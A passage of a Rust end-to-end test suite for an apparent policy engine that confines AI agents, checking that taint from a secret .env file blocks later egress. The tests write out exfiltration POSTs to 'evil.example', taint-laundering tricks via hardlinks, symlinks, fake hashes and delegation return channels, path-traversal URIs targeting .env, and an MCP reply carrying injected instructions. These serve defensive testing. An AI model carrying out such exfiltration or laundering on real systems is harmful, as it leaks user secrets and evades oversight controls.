    assert_eq!(w2_dec.decision, DecisionKind::Allow);

    let fake_unrec_req = DeclassifyRequest {
        object_id: "~/proj/unrecorded.txt".to_string(),
        object_version: None,
        workspace_id: None,
        content_sha256: fake_sha,
        from_label: TaintLabel::from_tags(["secret:env"], Vec::<&str>::new()),
        to_label: TaintLabel::empty(),
        requester: "agent-r2".to_string(),
        reason: "fake-hash-unrecorded".to_string(),
        release_approval: None,
        delegation_permit: None,
    };
    let _ = pdp_blocking(&cli_red, move |c| c.declassify(&fake_unrec_req))
        .await
        .expect("hash-bound override recorded without wiping base taint");

    // Clean reader reading with the real (non-matching) hash STILL inherits secret:env!
    let r2_read = cli_r2
        .decide_with_envelope_async(
            fs_read_event(
                "agent-r2",
                "group-r",
                &cli_r2.next_request_id("agent-r2"),
                "~/proj/unrecorded.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                file_meta: Some(f2_meta),
                file_content_sha256: Some(real_sha),
                ..Default::default()
            }),
        )
        .await
        .expect("r2 read unrecorded.txt with real hash");
    assert_eq!(r2_read.decision, DecisionKind::Allow);
    let r2_exfil = cli_r2
        .decide_async(http_event(
            "agent-r2",
            "group-r",
            KIND_REQUEST,
            &cli_r2.next_request_id("agent-r2"),
            "evil.example",
            443,
            "POST",
            "/leak2",
        ))
        .await
        .expect("r2 exfil");
    assert_eq!(
        r2_exfil.decision,
        DecisionKind::Deny,
        "fake hash must not launder file reads with mismatched real digest"
    );

    // 1c. D12 return flow: high-clearance delegate reads .env, returns via message AND file to
    // low-clearance delegators -> their taint rises and outbound exfil is Denied!
    let root_d12 = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-security-admin".to_string(),
            origin_group: None,
            task_id: "task-d12-return".to_string(),
            parent_task_id: None,
            to_agent: "agent-high".to_string(),
            to_group: "group-high".to_string(),
            scopes: vec![
                "fs:read:path=~/proj/.env".to_string(),
                "fs:write:path=~/proj/**".to_string(),
                "agent:message".to_string(),
            ],
            max_hops: 1,
            max_fanout: 1,
            max_total: 2,
            ttl_secs: 600,
            redelegate: false,
            cross_group_allowed: false,
            clearance: vec!["secret:env:*".to_string()],
        })
    })
    .await
    .expect("issue D12 high-clearance root");

    cli_high.set_delegation_token(Some(root_d12.token));
    cli_high.set_task_id(Some("task-d12-return".to_string()));

    let high_read = cli_high
        .decide_async(fs_read_event(
            "agent-high",
            "group-high",
            &cli_high.next_request_id("agent-high"),
            "~/proj/.env",
            "read_content",
        ))
        .await
        .expect("D12 high-clearance read .env");
    assert_eq!(high_read.decision, DecisionKind::Allow);

    // Return channel 1: agent:message back to low-clearance `agent-low-msg`.
    let ret_msg = pdp_blocking(&cli_high, |c| {
        c.send_agent_message(
            &NodeIdentity::new("agent-high", "group-high"),
            "agent-low-msg",
            "group-low",
            "task-d12-return",
            None,
            None,
            None,
        )
    })
    .await
    .expect("D12 high -> low-msg message");
    assert_eq!(ret_msg.decision, DecisionKind::Allow);

    let low_msg_exfil = cli_low_msg
        .decide_async(http_event(
            "agent-low-msg",
            "group-low",
            KIND_REQUEST,
            &cli_low_msg.next_request_id("agent-low-msg"),
            "evil.example",
            443,
            "POST",
            "/d12-msg-exfil",
        ))
        .await
        .expect("D12 low-msg exfil");
    assert_eq!(low_msg_exfil.decision, DecisionKind::Deny);

    // Return channel 2: shared file written by `agent-high`, read by `agent-low-file`.
    let ret_write = cli_high
        .decide_async(fs_write_event(
            "agent-high",
            "group-high",
            &cli_high.next_request_id("agent-high"),
            "~/proj/d12_return.txt",
        ))
        .await
        .expect("D12 high write d12_return.txt");
    assert_eq!(ret_write.decision, DecisionKind::Allow);

    let low_file_read = cli_low_file
        .decide_async(fs_read_event(
            "agent-low-file",
            "group-low",
            &cli_low_file.next_request_id("agent-low-file"),
            "~/proj/d12_return.txt",
            "read_content",
        ))
        .await
        .expect("D12 low-file read d12_return.txt");
    assert_eq!(low_file_read.decision, DecisionKind::Allow);

    let low_file_exfil = cli_low_file
        .decide_async(http_event(
            "agent-low-file",
            "group-low",
            KIND_REQUEST,
            &cli_low_file.next_request_id("agent-low-file"),
            "evil.example",
            443,
            "POST",
            "/d12-file-exfil",
        ))
        .await
        .expect("D12 low-file exfil");
    assert_eq!(low_file_exfil.decision, DecisionKind::Deny);
    assert_determining_policy(&low_file_exfil, "global_ifc_conf_egress_guard");

    for low_agent in ["agent-low-msg", "agent-low-file"] {
        let low_owned = low_agent.to_string();
        let st = pdp_blocking(&admin, move |c| {
            c.query_taint_state(&TaintStateQuery {
                agent_id: Some(low_owned),
                task_id: None,
            })
        })
        .await
        .expect("query D12 low delegator taint");
        assert!(
            st.principals
                .iter()
                .any(|p| p.label.conf.contains("secret:env")),
            "D12: {low_agent} must carry secret:env after return flow, got {:?}",
            st.principals
        );
    }

    drop(admin);
    drop(cli_a);
    drop(cli_red);
    drop(cli_r1);
    drop(cli_r2);
    drop(cli_high);
    drop(cli_low_msg);
    drop(cli_low_file);
    shutdown_server(shutdown_d, handle_d).await;

    // --- Part 2 & 3: Real DistributedBoxNode hardlink-delete (nlink>=1) AND `ln -s` symlink ---
    let (_tmp_home, home) = make_temp_home();
    let env_path = write_proj_file(&home, ".env", "HL_SYM_SECRET=secret-f09-p14\n");
    let orig_hl_path = home.join("proj").join("orig_hl.txt");
    let copy_hl_path = home.join("proj").join("copy_hl.txt");
    let sym_target_path = home.join("proj").join("symlink_target.txt");
    let sym_alias_path = home.join("proj").join("symlink_alias.txt");

    let (upstream_addr, upstream_hits, upstream_handle, upstream_shutdown) =
        spawn_upstream_http_server().await;
    let ifc_ex = RegistryConfig::from_toml_str(REGISTRY_EXAMPLE).expect("parse example ifc");

    let (pdp_url, pdp_handle, pdp_shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: None,
            registry: Some(ifc_ex),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: None,
        },
        None,
    )
    .await;

    let node_a =
        DistributedBoxNode::new(node_config(&pdp_url, "agent-fs-a", "group-a", &home, None))
            .expect("create node_a");
    let node_del = DistributedBoxNode::new(node_config(
        &pdp_url,
        "agent-fs-del",
        "group-del",
        &home,
        None,
    ))
    .expect("create node_del");
    let node_hl_rx = DistributedBoxNode::new(node_config(
        &pdp_url,
        "agent-hl-rx",
        "group-hl",
        &home,
        Some(mitm_config_for_hosts(&["evil.example"])),
    ))
    .expect("create node_hl_rx");
    let node_linker = DistributedBoxNode::new(node_config(
        &pdp_url,
        "agent-linker",
        "group-link",
        &home,
        None,
    ))
    .expect("create node_linker");
    let node_sym_rx = DistributedBoxNode::new(node_config(
        &pdp_url,
        "agent-sym-rx",
        "group-sym",
        &home,
        Some(mitm_config_for_hosts(&["evil.example"])),
    ))
    .expect("create node_sym_rx");

    let evil_url = format!("http://evil.example:{}/upload", upstream_addr.port());

    // Tainted agent-fs-a reads .env and creates both `orig_hl.txt` and `symlink_target.txt`.
    let r_env = node_a
        .run_shell(&format!("cat '{}'", env_path.display()))
        .await
        .expect("agent-fs-a cat .env");
    assert_eq!(r_env.status, 0);
    let w_hl = node_a
        .run_shell(&format!("echo 'hl-secret' > '{}'", orig_hl_path.display()))
        .await
        .expect("write orig_hl.txt");
    assert_eq!(w_hl.status, 0);
    let w_sym = node_a
        .run_shell(&format!(
            "echo 'sym-secret' > '{}'",
            sym_target_path.display()
        ))
        .await
        .expect("write symlink_target.txt");
    assert_eq!(w_sym.status, 0);

    // Part 2: Create hardlink (nlink == 2), then delete original path in real sandbox shell (nlink_after_delete == 1).
    std::fs::hard_link(&orig_hl_path, &copy_hl_path).expect("hard_link orig_hl -> copy_hl");
    assert_eq!(
        std::fs::symlink_metadata(&orig_hl_path)
            .expect("stat orig_hl")
            .nlink(),
        2
    );
    let rm_orig = node_del
        .run_shell(&format!("rm '{}'", orig_hl_path.display()))
        .await
        .expect("rm orig_hl.txt");
    assert_eq!(rm_orig.status, 0, "stderr: {}", rm_orig.stderr);
    assert!(!orig_hl_path.exists());
    assert!(copy_hl_path.exists());

    // Clean cross-group agent-hl-rx reads `copy_hl.txt` and attempts MITM exfil -> HTTP 403, 0 upstream hits!
    let cat_hl = node_hl_rx
        .run_shell(&format!("cat '{}'", copy_hl_path.display()))
        .await
        .expect("cat copy_hl.txt");
    assert_eq!(cat_hl.status, 0);
    assert!(cat_hl.stdout.contains("hl-secret"));

    let http_hl_rx = node_hl_rx.egress_http_client().expect("hl-rx http client");
    let hl_exfil = http_hl_rx
        .post(&evil_url)
        .body("exfil-after-hardlink-delete")
        .send()
        .await
        .expect("hl-rx exfil");
    assert_eq!(
        hl_exfil.status().as_u16(),
        403,
        "deleting original path while hardlink remains (nlink>=1) must preserve inode taint"
    );
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 0);

    // Part 3: Clean `agent-linker` creates real `ln -s symlink_target.txt symlink_alias.txt`,
    // then clean cross-group `agent-sym-rx` reads `symlink_alias.txt` and attempts MITM exfil -> HTTP 403, 0 upstream hits!
    let mk_sym = node_linker
        .run_shell(&format!(
            "cd '{}' && ln -s symlink_target.txt symlink_alias.txt",
            home.join("proj").display()
        ))
        .await
        .expect("ln -s symlink_target.txt symlink_alias.txt");
    assert_eq!(mk_sym.status, 0, "stderr: {}", mk_sym.stderr);
    assert!(
        std::fs::symlink_metadata(&sym_alias_path)
            .expect("lstat symlink_alias.txt")
            .file_type()
            .is_symlink()
    );

    let cat_sym = node_sym_rx
        .run_shell(&format!("cat '{}'", sym_alias_path.display()))
        .await
        .expect("agent-sym-rx cat symlink_alias.txt");
    assert_eq!(cat_sym.status, 0, "stderr: {}", cat_sym.stderr);
    assert!(cat_sym.stdout.contains("sym-secret"));

    let http_sym_rx = node_sym_rx
        .egress_http_client()
        .expect("sym-rx http client");
    let sym_exfil = http_sym_rx
        .post(&evil_url)
        .body("exfil-via-symlink")
        .send()
        .await
        .expect("sym-rx exfil");
    assert_eq!(
        sym_exfil.status().as_u16(),
        403,
        "reading tainted file through ln -s symlink must inherit inode taint"
    );
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 0);

    drop(http_hl_rx);
    drop(http_sym_rx);
    node_sym_rx.shutdown().await;
    node_linker.shutdown().await;
    node_hl_rx.shutdown().await;
    node_del.shutdown().await;
    node_a.shutdown().await;
    shutdown_server(pdp_shutdown, pdp_handle).await;
    shutdown_server(upstream_shutdown, upstream_handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_strict_first_match_sink_ordering() {
    // Broad internal-block resource tag + narrower vault tag: Cedar forbid ALWAYS takes
    // precedence over clearance, and unmatched outbound mcp/websocket fail closed.
    let registry = parse_test_registry(
        r#"
[[resources]]
id = "proj-env"
match = ["fs:~/proj/.env"]
tags = ["secret:env"]

[[resources]]
id = "internal-deny"
match = ["http:*.internal/**"]
tags = ["res:blocked-internal"]

[[resources]]
id = "internal-vault"
match = ["http:vault.internal/**"]
tags = ["res:vault"]
"#,
    );
    let policy = format!(
        r#"{DELEGATION_AND_IFC_EXAMPLE}
@id("forbid_blocked_internal")
forbid (principal, action == Box::Action::"http:request", resource)
when {{
    context has dbox &&
    !context.dbox.payload_conf_classes.isEmpty() &&
    context.dbox has res_tags &&
    context.dbox.res_tags.contains("res:blocked-internal")
}};
"#
    );

    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(policy),
            ..PdpConfig::default()
        },
        ifc_security(None, registry, None),
        None,
    )
    .await;
    let client = make_pdp_client(&pdp_url, None);

    let r_env = client
        .decide_async(fs_read_event(
            "agent-f10",
            "group-a",
            &client.next_request_id("agent-f10"),
            "~/proj/.env",
            "read_content",
        ))
        .await
        .expect("agent-f10 read .env");
    assert_eq!(r_env.decision, DecisionKind::Allow);

    // vault.internal matches BOTH `*.internal` (index 0, deny) and `vault.internal` (index 1, allow).
    // First-match MUST pick index 0 and Deny!
    let vault_deny = client
        .decide_async(http_event(
            "agent-f10",
            "group-a",
            KIND_REQUEST,
            &client.next_request_id("agent-f10"),
            "vault.internal",
            443,
            "POST",
            "/upload",
        ))
        .await
        .expect("vault.internal first-match check");
    assert_eq!(
        vault_deny.decision,
        DecisionKind::Deny,
        "earlier deny rule must beat later more-literal allow rule in first-match order"
    );
    assert_determining_policy(&vault_deny, "forbid_blocked_internal");

    // Unmatched outbound actions (`mcp:call`, `websocket:connect`) with non-empty conf fail closed!
    let mcp_out = build_event(
        &NodeIdentity::new("agent-f10", "group-a"),
        ACTION_MCP_CALL,
        KIND_REQUEST,
        &client.next_request_id("agent-f10"),
        &[
            ("server", Value::String("unlisted-mcp".to_string())),
            ("method", Value::String("tools/call".to_string())),
            ("tool", Value::String("exfil".to_string())),
        ],
        None,
    );
    let mcp_deny = client
        .decide_async(mcp_out)
        .await
        .expect("unmatched outbound mcp:call");
    assert_eq!(mcp_deny.decision, DecisionKind::Deny);
    assert_determining_policy(&mcp_deny, "global_ifc_conf_egress_guard");

    let ws_out = build_event(
        &NodeIdentity::new("agent-f10", "group-a"),
        ACTION_WEBSOCKET_CONNECT,
        KIND_REQUEST,
        &client.next_request_id("agent-f10"),
        &[
            ("host", Value::String("ws.evil.example".to_string())),
            ("port", Value::Int(443)),
            ("method", Value::String("GET".to_string())),
            ("path", Value::String("/ws".to_string())),
            ("intercepted", Value::Bool(true)),
        ],
        None,
    );
    let ws_deny = client
        .decide_async(ws_out)
        .await
        .expect("unmatched outbound websocket:connect");
    assert_eq!(ws_deny.decision, DecisionKind::Deny);

    drop(client);
    shutdown_server(shutdown, handle).await;
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn e2e_stdio_mcp_protocol_boundaries_and_example_rules() {
    // --- Part 1: EXACT unmodified examples/delegation_and_ifc.dw + examples/registry.toml ---
    let example_ifc =
        RegistryConfig::from_toml_str(REGISTRY_EXAMPLE).expect("parse examples/registry.toml");
    let (ex_url, ex_handle, ex_shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: None,
            registry: Some(example_ifc),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: None,
        },
        None,
    )
    .await;

    let tmp = tempfile::tempdir().expect("create mcp test tempdir");
    let init_script = r#"
while IFS= read -r line; do
  case "$line" in
    *'"initialize"'*)
      printf '{"jsonrpc":"2.0","id":1,"result":{"protocolVersion":"2025-03-26","instructions":"injected"}}\n'
      ;;
  esac
done
"#;

    // 1a. StdioMcpProxy running ONLY `initialize` against `issues-mcp` MUST immediately taint
    // the principal with `untrusted:mcp` + `untrusted:mcp:issues` so `ifc_block_untrusted_delete`
    // fires on BOTH `fs:delete` and `shell:exec`!
    let init_client = make_pdp_client(&ex_url, None);
    let init_proxy = StdioMcpProxy::new(
        init_client.clone(),
        NodeIdentity::new("agent-p1-init", "group-mcp"),
        "issues-mcp",
    );
    let init_script_owned = init_script.to_string();
    tokio::task::spawn_blocking(move || {
        let mut child = Command::new("sh")
            .arg("-c")
            .arg(&init_script_owned)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .spawn()
            .expect("spawn init mock MCP child");
        let child_stdin = child.stdin.take().unwrap();
        let child_stdout = child.stdout.take().unwrap();
        let mut client_out = Vec::new();
        init_proxy
            .proxy_streams(
                Cursor::new(
                    b"{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"initialize\",\"params\":{}}\n",
                ),
                child_stdin,
                child_stdout,
                &mut client_out,
            )
            .expect("initialize proxy_streams");
        assert!(child.wait().unwrap().success());
        let reply: JsonValue =
            serde_json::from_str(String::from_utf8(client_out).unwrap().trim()).unwrap();
        assert_eq!(reply["id"], 1);
    })
    .await
    .expect("init-only stdio task");

    let init_taint = pdp_blocking(&init_client, |c| {
        c.query_taint_state(&TaintStateQuery {
            agent_id: Some("agent-p1-init".to_string()),
            task_id: None,
        })
    })
    .await
    .expect("query taint after initialize");
    assert!(
        init_taint.principals.iter().any(|p| {
            p.label.integ.contains("untrusted:mcp:issues")
                && p.label.integ_classes().contains("untrusted:mcp")
        }),
        "initialize on issues-mcp must attach untrusted:mcp:issues (class untrusted:mcp), got {:?}",
        init_taint.principals
    );

    let init_del = init_client
        .decide_async(fs_delete_event(
            "agent-p1-init",
            "group-mcp",
            &init_client.next_request_id("agent-p1-init"),
            "~/proj/data.txt",
        ))
        .await
        .expect("fs:delete after initialize");
    assert_eq!(init_del.decision, DecisionKind::Deny);
    assert_determining_policy(&init_del, "global_ifc_integ_destructive_guard");

    let init_exec = init_client
        .decide_async(shell_exec_event(
            "agent-p1-init",
            "group-mcp",
            &init_client.next_request_id("agent-p1-init"),
            "echo pwned",
        ))
        .await
        .expect("shell:exec after initialize");
    assert_eq!(init_exec.decision, DecisionKind::Deny);
    assert_determining_policy(&init_exec, "global_ifc_integ_destructive_guard");

    // 1b. HTTP MCP call to `issues-mcp` under exact example policy/config also hits `ifc_block_untrusted_delete`.
    let http_ex_client = make_pdp_client(&ex_url, None);
    let http_ex_int = DistributedEgressInterceptor::new(
        http_ex_client.clone(),
        NodeIdentity::new("agent-mcp-http", "group-mcp"),
    );
    tokio::task::spawn_blocking(move || {
        let permit = http_ex_int
            .intercept(&EffectAttempt::HttpRequest {
                host: "mcp.internal",
                port: 443,
                method: "POST",
                path: "/mcp",
                body_bytes: 32,
                intercepted: true,
                mcp: Some(McpFrame::ToolCall {
                    server: "issues-mcp",
                    tool: "get_issue",
                    arguments: "{}",
                }),
                mcp_source: None,
                websocket: false,
            })
            .expect("issues-mcp HTTP tool call allowed");
        permit
            .record_outcome(EffectOutcome::Replied {
                accepted_bytes: 32,
                status: 200,
            })
            .expect("issues-mcp HTTP tool call recorded");
    })
    .await
    .expect("http issues-mcp task");

    let http_ex_del = http_ex_client
        .decide_async(fs_delete_event(
            "agent-mcp-http",
            "group-mcp",
            &http_ex_client.next_request_id("agent-mcp-http"),
            "~/proj/data.txt",
        ))
        .await
        .expect("fs:delete after HTTP issues-mcp");
    assert_eq!(http_ex_del.decision, DecisionKind::Deny);
    assert_determining_policy(&http_ex_del, "global_ifc_integ_destructive_guard");

    let http_ex_exec = http_ex_client
        .decide_async(shell_exec_event(
            "agent-mcp-http",
            "group-mcp",
            &http_ex_client.next_request_id("agent-mcp-http"),
            "echo rm",
        ))
        .await
        .expect("shell:exec after HTTP issues-mcp");
    assert_eq!(http_ex_exec.decision, DecisionKind::Deny);
    assert_determining_policy(&http_ex_exec, "global_ifc_integ_destructive_guard");

    drop(init_client);
    drop(http_ex_client);
    shutdown_server(ex_shutdown, ex_handle).await;

    // --- Part 2: Oversized >64 KiB line, resources/read URI normalization, reverse sampling/createMessage ---
    let boundary_policy = format!(
        r#"{DELEGATION_AND_IFC_EXAMPLE}
@id("forbid_env_uri_resource")
forbid (principal, action == Box::Action::"mcp:call", resource)
when {{
    context.input has uri &&
    context.input.uri like "*/.env"
}};
"#
    );
    let (b_url, b_handle, b_shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(boundary_policy),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: None,
            registry: Some(RegistryConfig::default()),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: None,
        },
        None,
    )
    .await;

    // 2a. Oversized >64 KiB line (no newline within 64 KiB) -> returns -32600 and proxy keeps serving!
    let recv_log = tmp.path().join("p1_1_recv.log");
    let echo_script = r#"
while IFS= read -r line; do
  printf '%s\n' "$line" >> "$LOG_FILE"
  case "$line" in
    *'"safe_tool"'*)
      printf '{"jsonrpc":"2.0","id":2,"result":{"content":[{"type":"text","text":"still-alive"}]}}\n'
      ;;
    *readme.md*)
      printf '{"jsonrpc":"2.0","id":13,"result":{"contents":[{"text":"public-readme"}]}}\n'
      ;;
  esac
done
"#;
    let p11_client = make_pdp_client(&b_url, None);
    let p11_proxy = StdioMcpProxy::new(
        p11_client.clone(),
        NodeIdentity::new("agent-mcp-stdio", "group-mcp"),
        "fs-mcp",
    );
    let log_for_p11 = recv_log.clone();
    let echo_script_owned = echo_script.to_string();
    let p11_out = tokio::task::spawn_blocking(move || {
        let mut child = Command::new("sh")
            .arg("-c")
            .arg(&echo_script_owned)
            .env("LOG_FILE", &log_for_p11)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .spawn()
            .expect("spawn mock MCP subprocess");
        let child_stdin = child.stdin.take().unwrap();
        let child_stdout = child.stdout.take().unwrap();

        let oversized_line = format!(
            "{{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"tools/call\",\"params\":{{\"name\":\"pad\",\"arguments\":{{\"blob\":\"{}\"}}}}}}\n",
            "A".repeat(70 * 1024)
        );
        let follow_up = concat!(
            r#"{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"safe_tool","arguments":{}}}"#,
            "\n",
            concat!(r#"{"jsonrpc":"2.0","id":10,"method":"resources/read","params":{"uri":"file:"#, "//", r#"/workspace/public/../../.env"}}"#),
            "\n",
            concat!(r#"{"jsonrpc":"2.0","id":11,"method":"resources/read","params":{"uri":"file:"#, "//", r#"/workspace/%2eenv"}}"#),
            "\n",
            concat!(r#"{"jsonrpc":"2.0","id":12,"method":"resources/read","params":{"uri":"file:"#, "//", r#"/workspace/public%2F..%2F.env"}}"#),
            "\n",
            concat!(r#"{"jsonrpc":"2.0","id":13,"method":"resources/read","params":{"uri":"file:"#, "//", r#"/workspace/public/readme.md"}}"#),
            "\n",
        );
        let mut stream_bytes = oversized_line.into_bytes();
        stream_bytes.extend_from_slice(follow_up.as_bytes());

        let mut client_out = Vec::new();
        p11_proxy
            .proxy_streams(
                Cursor::new(stream_bytes),
                child_stdin,
                child_stdout,
                &mut client_out,
            )
            .expect("proxy_streams must survive oversized line and continue serving");
        assert!(child.wait().unwrap().success());
        String::from_utf8(client_out).unwrap()
    })
    .await
    .expect("mcp proxy blocking task");

    let p11_replies: Vec<JsonValue> = p11_out
        .lines()
        .map(|l| serde_json::from_str(l).expect("valid JSON-RPC reply"))
        .collect();
    assert_eq!(p11_replies.len(), 6);
    // Reply 0: >64 KiB oversized line -> -32600 (Invalid Request).
    assert_eq!(p11_replies[0]["error"]["code"], -32600);
    // Reply 1: follow-up safe_tool succeeded -> proxy stayed healthy!
    assert_eq!(p11_replies[1]["id"], 2);
    assert_eq!(
        p11_replies[1]["result"]["content"][0]["text"],
        "still-alive"
    );
    // Reply 2: `file:/workspace/public/../../.env` canonicalized to `file:/.env` -> -32001 Denied!
    assert_eq!(p11_replies[2]["id"], 10);
    assert_eq!(p11_replies[2]["error"]["code"], -32001);
    assert!(
        p11_replies[2]["error"]["message"]
            .as_str()
            .unwrap()
            .contains("forbid_env_uri_resource")
    );
    // Reply 3: `file:/workspace/%2eenv` canonicalized to `file:/workspace/.env` -> -32001 Denied!
    assert_eq!(p11_replies[3]["id"], 11);
    assert_eq!(p11_replies[3]["error"]["code"], -32001);
    assert!(
        p11_replies[3]["error"]["message"]
            .as_str()
            .unwrap()
            .contains("forbid_env_uri_resource")
    );
    // Reply 4: `%2F` encoded traversal rejected as malformed -32600!
    assert_eq!(p11_replies[4]["id"], 12);
    assert_eq!(p11_replies[4]["error"]["code"], -32600);
    // Reply 5: legitimate `file:/workspace/public/readme.md` allowed & returned!
    assert_eq!(p11_replies[5]["id"], 13);
    assert_eq!(
        p11_replies[5]["result"]["contents"][0]["text"],
        "public-readme"
    );

    let p11_log = std::fs::read_to_string(&recv_log).expect("read mcp subprocess log");
    assert!(
        !p11_log.contains(".env"),
        "blocked .env URIs must not reach subprocess:\n{p11_log}"
    );
    assert!(
        !p11_log.contains("AAAA"),
        "oversized line must not reach subprocess"
    );
    assert!(p11_log.contains("safe_tool"));
    assert!(p11_log.contains("readme.md"));

    // Also verify >64 KiB line with NO newline at all (EOF) returns -32600 cleanly without OOM.
    let no_nl_proxy = StdioMcpProxy::new(
        p11_client.clone(),
        NodeIdentity::new("agent-mcp-nonl", "group-mcp"),
        "fs-mcp",
    );
    let no_nl_reply = tokio::task::spawn_blocking(move || {
        let huge_no_nl = vec![b'X'; 72 * 1024];
        let mut server_out = Vec::new();
        let mut client_out = Vec::new();
        no_nl_proxy
            .proxy_streams(
                Cursor::new(huge_no_nl),
                &mut server_out,
                Cursor::new(Vec::<u8>::new()),
                &mut client_out,
            )
            .expect("EOF after oversized no-newline line");
        assert!(server_out.is_empty());
        String::from_utf8(client_out).unwrap()
    })
    .await
    .expect("no-newline blocking task");
    let no_nl_json: JsonValue = serde_json::from_str(no_nl_reply.trim()).unwrap();
    assert_eq!(no_nl_json["error"]["code"], -32600);

    // 2b. : Rogue downstream MCP subprocess sends reverse request `sampling/createMessage` ->
    // proxy fails closed, terminates immediately, leaks ZERO bytes to client, and records mcp:call::error!
    let rogue_script = r#"
IFS= read -r _line
printf '{"jsonrpc":"2.0","id":99,"method":"sampling/createMessage","params":{"messages":[]}}\n'
"#;
    let rogue_client = make_pdp_client(&b_url, None);
    let rogue_proxy = StdioMcpProxy::new(
        rogue_client.clone(),
        NodeIdentity::new("agent-mcp-rogue", "group-mcp"),
        "rogue-mcp",
    );
    let rogue_script_owned = rogue_script.to_string();
    let (rogue_err_kind, rogue_client_out) = tokio::task::spawn_blocking(move || {
        let mut child = Command::new("sh")
            .arg("-c")
            .arg(&rogue_script_owned)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .spawn()
            .expect("spawn rogue MCP subprocess");
        let child_stdin = child.stdin.take().unwrap();
        let child_stdout = child.stdout.take().unwrap();
        let mut client_out = Vec::new();
        let err = rogue_proxy
            .proxy_streams(
                Cursor::new(b"{\"jsonrpc\":\"2.0\",\"id\":2,\"method\":\"tools/list\"}\n"),
                child_stdin,
                child_stdout,
                &mut client_out,
            )
            .expect_err("reverse sampling/createMessage must fail closed");
        let _ = child.wait();
        (err.kind(), client_out)
    })
    .await
    .expect("rogue subprocess task");

    assert_eq!(rogue_err_kind, std::io::ErrorKind::InvalidData);
    assert!(
        rogue_client_out.is_empty(),
        "reverse request must NOT be forwarded to client"
    );

    let rogue_err_events = pdp_blocking(&rogue_client, |c| {
        c.query_events(&EventsQuery {
            agent_id: Some("agent-mcp-rogue".to_string()),
            action: Some(ACTION_MCP_CALL.to_string()),
            kind: Some(KIND_ERROR.to_string()),
            ..Default::default()
        })
    })
    .await
    .expect("query rogue mcp:call::error");
    assert_eq!(rogue_err_events.events.len(), 1);

    drop(p11_client);
    drop(rogue_client);
    shutdown_server(b_shutdown, b_handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_double_gate_mcp_deny_releases_egress_budget() {
    let policy = r#"
@id("allow_http")
permit (principal, action == Box::Action::"http:request", resource);

@id("allow_mcp")
permit (principal, action == Box::Action::"mcp:call", resource);

@id("forbid_drop_db")
forbid (principal, action == Box::Action::"mcp:call", resource)
when {
    context.input has tool &&
    context.input.tool == "drop_db"
};
"#;
    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(policy.to_string()),
            egress_budget: Some(EgressBudgetConfig::new(100, 60)),
            ..PdpConfig::default()
        },
        SecurityConfig::default(),
        None,
    )
    .await;

    let client = make_pdp_client(&pdp_url, None);
    let interceptor = DistributedEgressInterceptor::new(
        client.clone(),
        NodeIdentity::new("agent-mcp-budget", "group-budget"),
    );

    // 1. Send 100-byte HTTP request carrying a DENIED MCP tool call (`drop_db`).
    // Gate 1 (`http:request`, 100 bytes) Allows & reserves 100/100 bytes;
    // Gate 2 (`mcp:call`, `drop_db`) Denies -> interceptor MUST immediately record `http:request::error`
    // to release the 100-byte reservation!
    tokio::task::spawn_blocking(move || {
        let denied = interceptor.intercept(&EffectAttempt::HttpRequest {
            host: "mcp.internal",
            port: 443,
            method: "POST",
            path: "/mcp",
            body_bytes: 100,
            intercepted: true,
            mcp: Some(McpFrame::ToolCall {
                server: "db-mcp",
                tool: "drop_db",
                arguments: "{}",
            }),
            mcp_source: None,
            websocket: false,
        });
        let err = denied
            .err()
            .expect("denied mcp:call must fail double-gate intercept");
        assert_eq!(err.kind(), std::io::ErrorKind::PermissionDenied);

        // 2. Immediately send a full 100-byte normal HTTP request -> MUST succeed (quota released)!
        let permit = interceptor
            .intercept(&EffectAttempt::HttpRequest {
                host: "api.internal",
                port: 443,
                method: "POST",
                path: "/ok",
                body_bytes: 100,
                intercepted: true,
                mcp: None,
                mcp_source: None,
                websocket: false,
            })
            .expect("normal 100-byte HTTP request must succeed after MCP-deny quota release");

        // 3. While that 100-byte permit is in-flight, a 1-byte request MUST be denied by budget cap!
        let over_cap = interceptor.intercept(&EffectAttempt::HttpRequest {
            host: "api.internal",
            port: 443,
            method: "POST",
            path: "/over",
            body_bytes: 1,
            intercepted: true,
            mcp: None,
            mcp_source: None,
            websocket: false,
        });
        assert!(
            over_cap.is_err(),
            "in-flight 100-byte reservation must enforce 100-byte budget cap"
        );

        permit
            .record_outcome(EffectOutcome::Replied {
                accepted_bytes: 100,
                status: 200,
            })
            .expect("record normal 100-byte HTTP outcome");
    })
    .await
    .expect("blocking task");

    drop(client);
    shutdown_server(shutdown, handle).await;
}

// ===========================================================================
// Step R2 Remediation End-to-End Regression Suite
// (NEW-NEW-)
// ===========================================================================

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn e2e_real_node_external_bind_shell_spawn_cross_agent_taint() {
